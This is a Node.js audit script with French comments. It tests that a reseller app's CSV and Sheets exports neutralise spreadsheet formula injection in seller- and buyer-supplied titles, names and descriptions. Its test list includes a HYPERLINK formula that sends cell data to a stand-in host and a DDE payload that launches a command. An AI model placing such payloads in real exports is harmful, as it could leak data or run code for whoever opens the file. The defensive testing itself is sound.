// ════════════════════════════════════════════════════════════════════════════
//  Exports CSV sans formule (revue stock, 29 déc.) — src/exportDonnees.js `csvDe` / `csvSheets` et src/copieAnnonces.js
//  EXÉCUTÉS : un titre choisi par un autre vendeur qui commence par = + - @ (ou tabulation) sort INERTE (apostrophe devant),
//  dans achats.csv, la feuille Sheets et annonces.csv ; un montant écrit par `nb` (« -12,50 ») reste un nombre.
//  --mutation : `inerte` remplacée par l'identité sur une COPIE ⇒ ce contrôle doit être rouge.
// ════════════════════════════════════════════════════════════════════════════
'use strict';
const fs = require('fs'), path = require('path'), os = require('os');
const { pathToFileURL } = require('url');
const RACINE = path.join(__dirname, '..');
const SRC = path.join(RACINE, 'src');
const PIEGES = ['=HYPERLINK("https://x.example/?d="&C2,"Nike")', '+1+1', '@SUM(A1)', '-2+3', '\tcmd', '=cmd|\' /C calc\'!A0'];

async function juger(dir) {
  const E = await import(pathToFileURL(path.join(dir, 'exportDonnees.js')).href + '?t=' + Math.random());
  const C = await import(pathToFileURL(path.join(dir, 'copieAnnonces.js')).href + '?t=' + Math.random());
  const pb = []; const ok = (c, m) => { if (!c) pb.push(m); };
  const formule = (cel) => /^[=+\-@\t\r]/.test(String(cel).replace(/^"/, '')) && !/^-\d+(?:[.,]\d+)?$/.test(cel);
  for (const t of PIEGES) {
    const csv = E.csvDe([['Titre', 'Prix'], [t, '-12,50']]);
    const l = E.lireCsv(csv)[1];
    ok(l && !formule(l[0]) && l[0] === "'" + t, `csvDe : « ${t} » sort inerte (lu : ${l && l[0]})`);
    ok(l && l[1] === '-12,50', 'csvDe : un montant négatif reste un nombre');
    const sh = E.csvSheets([['Titre', 'Prix'], [t, '-12,50']]).replace(/^\uFEFF/, '').split('\r\n')[1];
    ok(sh && !formule(sh.split(',')[0]) , `csvSheets : « ${t} » sort inerte (${sh})`);
    ok(sh && /-12\.50$/.test(sh), 'csvSheets : un montant négatif reste un nombre');
    const F = C.fichiersCopie({ login: 'x', annonces: [{ id: 1, numero: '', titre: t, prix: 10, devise: 'EUR', etat: 'en ligne', description: t, lien: '', photos: [] }] });
    const csvA = F.fichiers.find((f) => /annonces\.csv$/.test(f.nom));
    const lA = csvA && E.lireCsv(csvA.texte).find((r) => r.length > 2 && r[0] !== 'N°');
    ok(lA && lA[1] === "'" + t && lA[5] === "'" + t, `annonces.csv : titre et description « ${t} » inertes (${lA && lA[1]})`);
  }
  const F = E.feuillesExport({ achats: [{ date: '2026-12-01', compte: 'c', tx: '1', title: '=HYPERLINK("x")', prix: 10 }] });
  const a = F.find((f) => f.nom === 'achats');
  const lu = E.lireCsv(E.csvDe(a.lignes));
  ok(lu.slice(1).every((r) => r.every((c) => !formule(c))), 'achats.csv : aucune cellule ne commence par une formule');
  return pb;
}

// (29 déc., revue sécurité) Les AUTRES exports, EXÉCUTÉS : achats et stock (selectionSerie), registre des factures Pro (le nom
// que l'acheteur a tapé), qualité des annonces. Puis une garde sur tout src/ : une cellule qui double les guillemets passe
// par `sansFormule` / `inerte` (ou neutralise = + - @ elle-même) dans les 3 lignes qui la précèdent.
async function jugerAutres(racineSrc) {
  const pb = []; const ok = (c, m) => { if (!c) pb.push(m); };
  const imp = (f) => import(pathToFileURL(path.join(racineSrc, f)).href + '?t=' + Math.random());
  const formule = (cel) => /^[=+\-@\t\r]/.test(String(cel).replace(/^"/, '')) && !/^-\d+(?:[.,]\d+)?$/.test(cel);
  const cellules = (csv) => csv.replace(/^\uFEFF/, '').split(/\r?\n/).filter(Boolean).flatMap((l) => l.split(/;(?=(?:[^"]*"[^"]*")*[^"]*$)/));
  const S = await imp('selectionSerie.js'), R = await imp('facturePro/registre.js'), Q = await imp('qualite/annonces.js');
  for (const t of PIEGES) {
    const c1 = cellules(S.csvDe(['Article', 'Prix'], [[t, '-12,50']]));
    ok(c1.every((c) => !formule(c)) && c1.includes('-12,50'), `selectionSerie.csvDe (achats, stock) : « ${t} » inerte, le montant reste un nombre (${c1.join(' | ')})`);
    const c2 = cellules(R.csvRegistre([{ numero: 'F-1', emiseJour: '2026-12-01', venteJour: '2026-12-01', acheteur: t, designation: t, ht: 1000, tva: 0, ttc: 1000, regime: 'franchise' }]));
    ok(c2.every((c) => !formule(c)), `facturePro csvRegistre : un client « ${t} » sort inerte`);
    const c3 = cellules(Q.csvExport([{ plateforme: 'vinted', titre: t, description: t, prix: 12 }]));
    ok(c3.every((c) => !formule(c)), `qualite csvExport : un titre « ${t} » sort inerte`);
  }
  const fichiers = [];
  const parcourir = (d) => { for (const f of fs.readdirSync(d, { withFileTypes: true })) { const p = path.join(d, f.name); if (f.isDirectory()) parcourir(p); else if (/\.(?:js|jsx)$/.test(f.name)) fichiers.push(p); } };
  parcourir(racineSrc);
  const nues = [];
  for (const f of fichiers) {
    const lignes = fs.readFileSync(f, 'utf8').split('\n');
    lignes.forEach((l, i) => {
      if (!/replace\(\/"\/g, ?'""'\)/.test(l) || /^\s*\/\//.test(l)) return;
      const autour = lignes.slice(Math.max(0, i - 3), i + 1).join('\n');
      if (!/sansFormule|inerte|\^\[=\+\\-@/.test(autour)) nues.push(path.relative(racineSrc, f) + ':' + (i + 1));
    });
  }
  ok(!nues.length, `toute cellule CSV qui double les guillemets la rend inerte d'abord — sans : ${nues.join(', ')}`);
  return pb;
}

(async () => {
  if (process.argv.includes('--mutation')) {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'csvf-'));
    for (const f of fs.readdirSync(SRC)) if (/\.js$/.test(f)) fs.copyFileSync(path.join(SRC, f), path.join(tmp, f));
    const p = path.join(tmp, 'exportDonnees.js');
    const s = fs.readFileSync(p, 'utf8');
    const m = s.replace(/export const inerte = \(s\) => [^\n]*/, 'export const inerte = (s) => s;');
    if (m === s) { console.error('❌ mutation : `inerte` introuvable'); process.exit(1); }
    fs.writeFileSync(p, m);
    const pb = await juger(tmp);
    fs.rmSync(tmp, { recursive: true, force: true });
    if (!pb.length) { console.error('❌ mutation : `inerte` affaiblie et le contrôle reste vert'); process.exit(1); }
    console.log(`✅ mutation : \`inerte\` affaiblie ⇒ ${pb.length} rouge(s)`);
    return;
  }
  if (process.argv.includes('--mutation-autres')) {
    // `sansFormule` affaiblie sur une COPIE de src/ ⇒ les exports exécutés doivent être rouges.
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'csvf2-'));
    fs.cpSync(SRC, tmp, { recursive: true });
    const p = path.join(tmp, 'celluleCsv.js'), s0 = fs.readFileSync(p, 'utf8');
    fs.writeFileSync(p, s0.replace(/export const sansFormule = \(v\) => \{[\s\S]*?\n\};/, 'export const sansFormule = (v) => String(v == null ? "" : v);'));
    const pb = await jugerAutres(tmp);
    fs.rmSync(tmp, { recursive: true, force: true });
    if (!pb.length) { console.error('❌ mutation : `sansFormule` affaiblie et le contrôle reste vert'); process.exit(1); }
    console.log(`✅ mutation : \`sansFormule\` affaiblie ⇒ ${pb.length} rouge(s)`);
    return;
  }
  const pb = [...(await juger(SRC)), ...(await jugerAutres(SRC))];
  if (pb.length) { pb.forEach((m) => console.error('❌ ' + m)); console.error(`❌ audit-csv-formules : ${pb.length} rouge(s)`); process.exit(1); }
  console.log('✅ audit-csv-formules : aucun texte ne sort en formule (achats.csv, Sheets, annonces.csv, achats/stock, registre Pro, qualité, et toute cellule de src/)');
})().catch((e) => { console.error('❌ ' + (e && e.stack || e)); process.exit(1); });
